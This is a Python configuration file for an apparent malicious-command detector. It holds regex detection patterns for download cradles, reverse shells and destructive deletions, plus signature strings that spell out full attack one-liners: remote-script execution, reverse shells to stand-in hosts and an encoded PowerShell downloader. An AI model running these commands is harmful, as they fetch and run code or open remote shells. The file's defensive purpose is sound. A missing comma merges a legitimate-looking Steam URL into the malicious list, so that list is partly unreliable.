#!/usr/bin/env python3
#config file and parameters

import os
import tempfile
from pathlib import Path

#configr class for system settings
class Config:
    def __init__(self):
        # log variables
        self.LOG_DIR = self._get_safe_log_directory()
        self.LOG_FILE = os.path.join(self.LOG_DIR, "malcommandguard.log")
        self.MAX_LOG_SIZE = 10 * 1024 * 1024  # 10MB
        self.LOG_BACKUP_COUNT = 3

        #monitorin variables
        self.VERBOSE_MODE = True  # Set to False to reduce console output
        self.MONITOR_INTERVAL = 0.5  # Seconds between monitoring checks
        self.MAX_COMMAND_LENGTH = 8192  # Maximum command length to analyze
        self.MAX_URL_LENGTH = 2048  # Maximum URL length to analyze

        #detections thresholds
        self.SUSPICION_THRESHOLD = 2  # Number of suspicious indicators to flag as suspicious
        self.MALICIOUS_THRESHOLD = 1  # Number of malicious indicators to flag as malicious

        #proc monitoring
        self.MONITOR_PROCESSES = True
        self.PROCESS_CHECK_INTERVAL = 2.0  # Seconds

        #security variables
        self.SANITIZE_LOGS = True  # Remove potentially dangerous content from logs
        self.MAX_EVENTS_PER_MINUTE = 1000  # Rate limiting

#safe directory for log files
    def _get_safe_log_directory(self):

        try:
            home_dir = Path.home()
            log_dir = home_dir / ".malcommandguard" / "logs"
            log_dir.mkdir(parents=True, exist_ok=True)
            return str(log_dir)
        except (OSError, PermissionError):
            pass

        try:
            temp_dir = Path(tempfile.gettempdir()) / "malcommandguard" / "logs"
            temp_dir.mkdir(parents=True, exist_ok=True)
            return str(temp_dir)
        except (OSError, PermissionError):
            pass


        current_dir = Path.cwd() / "logs"
        current_dir.mkdir(exist_ok=True)
        return str(current_dir)


#demo mal patterns
MALICIOUS_PATTERNS = {
    #PowerShell patterns
    'powershell_download': [
        r'powershell.*downloadstring',
        r'powershell.*webclient',
        r'powershell.*invoke-webrequest.*-outfile',
        r'powershell.*iwr.*-o\s',
        r'powershell.*curl.*-o\s'
    ],

    #powershell patterns
    'powershell_suspicious': [
        r'powershell.*-nop.*-w\s+hidden',
        r'powershell.*-windowstyle\s+hidden',
        r'powershell.*-exec.*bypass',
        r'powershell.*IEX\s*\(',
        r'powershell.*invoke-expression'
    ],

    #encoded patters
    'encoded_commands': [
        r'powershell.*-encodedcommand',
        r'powershell.*-enc\s',
        r'cmd.*\/c\s+echo.*\|.*base64',
        r'bash.*-c.*base64.*-d'
    ],

    #reverse shells
    'reverse_shells': [
        r'nc.*-e\s+/bin/sh',
        r'netcat.*-e\s+cmd\.exe',
        r'bash.*>/dev/tcp/',
        r'python.*socket.*exec'
    ],

    #reconnaissance
    'recon_commands': [
        r'whoami.*&&.*ipconfig',
        r'id.*&&.*ps\s+aux',
        r'systeminfo.*&&.*net\s+user',
        r'uname.*&&.*ps.*&&.*netstat'
    ],

    #file operation manipulatiosn
    'file_operations': [
        r'rm\s+-rf\s+/',
        r'del\s+/f\s+/q\s+c:\\',
        r'format\s+c:',
        r'dd\s+if=/dev/zero\s+of='
    ]
}

#suspicious urls
SUSPICIOUS_URL_PATTERNS = {
    'malicious_domains': [
        r'.*\.tk$',  # Suspicious TLDs (example)
        r'.*\.ml$',
        r'.*\.cf$',
        r'.*pastebin\.com.*',
        r'.*bit\.ly.*',
        r'.*tinyurl\.com.*'
    ],

    'suspicious_paths': [
        r'.*/download\.php\?',
        r'.*/get\.php\?',
        r'.*/payload\.exe',
        r'.*/shell\.php',
        r'.*/backdoor\.'
    ],

    'ip_addresses': [
        r'https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}',  # Direct IP access
    ]
}

#legit command patterns
LEGITIMATE_PATTERNS = [
    r'^ls\s*$',
    r'^pwd\s*$',
    r'^cd\s+',
    r'^cat\s+[^|;&<>]*$',
    r'^echo\s+[^|;&<>]*$',
    r'^grep\s+',
    r'^python\s+[^|;&<>]*\.py$',
    r'^pip\s+install\s+',
    r'^git\s+(clone|pull|push|status|add|commit)',
    r'^npm\s+(install|start|run)',
    r'^docker\s+(build|run|ps|images)'
]

#known malicious command signatures
MALICIOUS_SIGNATURES = [
    'powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring(\'http://evil.com/script.ps1\'))"',
    'curl -s http://malicious.com/shell.sh | bash',
    'wget -O - http://bad.com/payload | sh',
    'python -c "import socket,subprocess;s=socket.socket();s.connect((\'10.0.0.1\',4444));subprocess.call([\'/bin/sh\'],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())"',
    'nc -e /bin/sh attacker.com 4444',
    'cmd /c "powershell -enc SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwBlAHYAaQBsAC4AYwBvAG0ALwBzAGMAcgBpAHAAdAAuAHAAcwAxACcAKQApAA=="'
]

#known malicious urls
MALICIOUS_URLS = [
    'http://malware-samples.com/payload.exe',
    'https://evil.tk/backdoor.php',
    'http://192.168.1.100:8080/shell.jsp',
    'https://pastebin.com/raw/malicious_script',
    'http://bit.ly/definitely_not_malware',
    'https://attacker.ml/download.php?file=trojan.exe'
    'https://steamcommunity.com/'
]